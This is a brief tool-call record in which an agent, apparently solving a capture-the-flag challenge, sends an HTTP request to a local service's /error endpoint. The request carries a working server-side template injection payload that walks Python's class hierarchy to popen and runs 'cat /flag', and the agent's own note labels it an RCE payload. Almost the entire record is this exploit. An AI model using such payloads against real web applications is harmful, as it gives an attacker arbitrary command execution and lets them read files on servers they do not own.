# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 利用self.__class__注入RCE payload读取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 无flag则尝试其他RCE链","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","keyword":"flag","method":"GET","query-params":"error_type={{self.__class__.__bases__[0].__subclasses__()[132].__init__.__globals__['popen']('cat /flag').read()}}\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"human_readable_thought":"利用self.__class__注入RCE payload读取flag","identifier":"ssti_rce_via_self_class","next_movements":[]}
```

